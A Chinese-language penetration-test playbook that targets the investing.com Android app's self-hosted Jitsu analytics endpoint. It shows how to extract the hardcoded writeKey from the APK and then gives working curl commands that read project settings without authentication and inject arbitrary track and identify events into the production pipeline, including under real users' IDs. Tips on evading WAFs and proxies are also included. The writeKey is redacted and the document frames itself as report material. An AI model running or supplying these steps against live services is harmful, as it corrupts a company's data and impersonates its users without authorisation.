# Jitsu（Segment 兼容）采集端点 · 客户端硬编码 writeKey → 匿名读项目配置 + 任意事件写入

## 0. 一句话
从客户端（APK / ipa / Web bundle）里抠出 Jitsu writeKey，用 `base64(writeKey + ":")` 作 HTTP Basic，
即可在**无任何账号**的情况下：
- ① 匿名读 `/v1/projects/{writeKey}/settings`（项目配置，回显 writeKey 本身）；
- ② `POST /v1/batch` 往**生产**分析管道写入任意 track / identify 事件，并可指定任意真实 `user_id` 冒充用户。

该端点典型形态：CNAME → `cname.jitsu.com` → GCP LB，响应头 `via: 1.1 google`、**无 cf-ray**（不经 Cloudflare）。

## 1. 前置
- 能拿到目标客户端（Android APK / iOS ipa / Web bundle 任一；analytics SDK 的 writeKey 一律在客户端）
- 工具：`jadx`（或 `python -m zipfile` 解包 + dex 字符串搜索）、`curl`、`base64`、`dig`
- 任意联网主机，**不需要任何账号**
- 本机若有全局代理 / TUN / fake-IP：curl 加 `--noproxy '*'`（必要时 `-k`）与 `--resolve` 钉真实 IP

## 2. 定位 apiHost 与 writeKey（静态）

```bash
jadx -d jadx_out app.apk                       # 或 python -m zipfile -e app.apk apk_out/
grep -rn "apiHost" jadx_out/sources | head
grep -rin "writekey\|write_key\|apiKey" jadx_out/sources | head -50
```

本次目标（investing.com Android App `com.fusionmedia.investing` v6.53）实测位置：
```
defpackage/u1l.java:168-170   k04Var.h = "datainternal.investing.com/v1";
                              k04Var.i = "datainternal.investing.com/v1";
defpackage/ew0.java:95        map.put("writekey", "<32hex>:<32chars>");
defpackage/kig.java:34,47     同上
defpackage/vwh.java:64        第二枚同格式 writeKey（不同项目，逐一试）
```
> 关键点：先找 `apiHost` 判断是 Segment 官方还是自托管 Jitsu——指向自有域名（尤其带 `/v1`）就意味着**没有 Segment 官方的域名白名单/限流**，大概率裸奔。

## 3. 网络与指纹确认

```bash
dig +short datainternal.investing.com CNAME    # → cname.jitsu.com
curl -isk --noproxy '*' https://datainternal.investing.com/health
# HTTP/1.1 200 OK
# {"status":"pass"}                       ← 17B
# via: 1.1 google    （无 cf-ray ⇒ GCP LB，非 Cloudflare）
```

不带凭据打采集口，看 Jitsu 指纹（负控基线）：

```bash
curl -sk --noproxy '*' -X POST https://datainternal.investing.com/v1/batch \
  -H 'Content-Type: application/json' --data '{"batch":[]}'
# 401 {"error":"stream not found: for: [slug: ][domain: datainternal.investing.com][writeKey: ][ingestType: writeKey]"}
```

## 4. 匿名读项目配置（不带任何 Authorization）

```bash
WK='<32hex>:<32chars>'
curl -sk --noproxy '*' "https://datainternal.investing.com/v1/projects/${WK}/settings"
# 200 / 334B
# {"integrations":{"Segment.io":{"apiKey":"<writeKey>",
#    "versionSettings":{"version":"4.4.7","componentTypes":["browser"]}}},
#  "plan":{"track":{"__default":{"enabled":true}},
#          "identify":{"__default":{"enabled":true}},
#          "group":{"__default":{"enabled":true}}},
#  "analyticsNextEnabled":true}
```
判据：不带 Authorization 仍 200 且 body 含 `Segment.io.apiKey` → 项目级未授权读成立。

## 5. 认证写入（仅用客户端凭据）

```bash
AUTH=$(printf '%s' "${WK}:" | base64 | tr -d '\n')   # ← 注意 writeKey 本身含 ':'，末尾再补一个 ':'
curl -sk --noproxy '*' -X POST "https://datainternal.investing.com/v1/batch" \
  -H "Authorization: Basic ${AUTH}" \
  -H 'Content-Type: application/json' \
  --data '{"batch":[{"type":"track","event":"probe_test","userId":"probe-1234",
                     "properties":{"src":"pentest"}}],
           "sentAt":"2026-11-06T20:40:00Z"}'
# HTTP/1.1 200 OK
# {"ok":true,"okEvents":1,"receivedEvents":1}
```

冒充真实会员（identify 事件指定他人 user_id）：

```bash
curl -sk --noproxy '*' -X POST "https://datainternal.investing.com/v1/batch" \
  -H "Authorization: Basic ${AUTH}" -H 'Content-Type: application/json' \
  --data '{"batch":[{"type":"identify","userId":"<真实会员ID>",
                     "traits":{"email":"probe@example.invalid"},
                     "timestamp":"2026-11-06T20:45:00Z"}],
           "sentAt":"2026-11-06T20:45:00Z"}'
# 200 {"ok":true,"okEvents":1,"receivedEvents":1}
```

## 6. 判据汇总
| 检查 | 期望 | 含义 |
|---|---|---|
| `GET /health` | 200 `{"status":"pass"}`，`via: 1.1 google`，无 `cf-ray` | 直达 Jitsu/GCP LB，无边缘 WAF |
| 无凭据 `POST /v1/batch` | 401 `stream not found ... [writeKey: ]` | Jitsu 指纹 + 负控 |
| 无 Authorization `GET /v1/projects/$WK/settings` | 200 且含 `Segment.io.apiKey` | 项目配置匿名可读 |
| 带 Basic `POST /v1/batch` | 200 `{"ok":true,"okEvents":N,"receivedEvents":N}` | 生产管道写入成功 |
| 同 key 打同 LB 上的 QA 域 | 200 | QA/线上共用项目 |

## 7. 常见失败原因
- **401 一直**：Basic 值算错。`writeKey` 内含 `:`，必须是 `base64(writeKey + ":")`；别用 `-u "$WK:"` 直接传（curl 的 `-u` 会做 base64 但也会把 key 里的冒号当分隔符，实际行为取决于版本，用显式拼串最稳）。
- **404 / 404 空白页**：`apiHost` 已含 `/v1`，你又拼了一次 `/v1/batch`；或该域名走了 WAF 兜底（对比 `/health` 是否仍 200）。
- **连接被劫 / 超时**：本机 TUN / fake-IP / 全局代理。用 `--noproxy '*'`，必要时 `--resolve host:443:<真实IP>`。
- **403 但 /health 200**：前置 CDN/WAF 只拦特定 UA/路径，换浏览器 UA 或改走源站 IP。
- **200 但 `okEvents:0`**：batch 里事件 schema 不合法（缺 `type` / `userId`），或该 writeKey 对应项目已禁用 track（看 settings 里的 `plan`）。

## 8. 影响与边界（写报告必须写清）
- 影响面：**分析/埋点数据污染**（可无限注入伪造事件、拉高/压低任何事件与转化率、污染 A/B 与归因）、**冒充任意 user_id 写身份事件**、**项目配置与 writeKey 泄露**。
- **边界**：Jitsu 的 HTTP 面只有 ingestion + project settings，**没有事件查询 / export 数据面**。因此本漏洞**读不到**用户手机号、邮箱等 PII，不要把它写成"全站用户信息泄露"。真正的用户数据面在别的服务（本靶标另有 endpoints 网关类问题，属独立条目）。
- 同 IP / 同 LB 上的 QA 环境（`dataqa.<domain>` 一类）与线上共用同一 writeKey ⇒ 一处泄露两处可用。
- 探针事件真实落入生产管道，**无删除接口**（无 delete / export），写探针时事件名带唯一随机串，报告里声明已写入。
- 该 key 存在**公开 APK 中**，属"公开可获取的硬编码凭据"，但仍是活凭据，正文一律脱敏为占位符；复现时按第 2 步自行提取。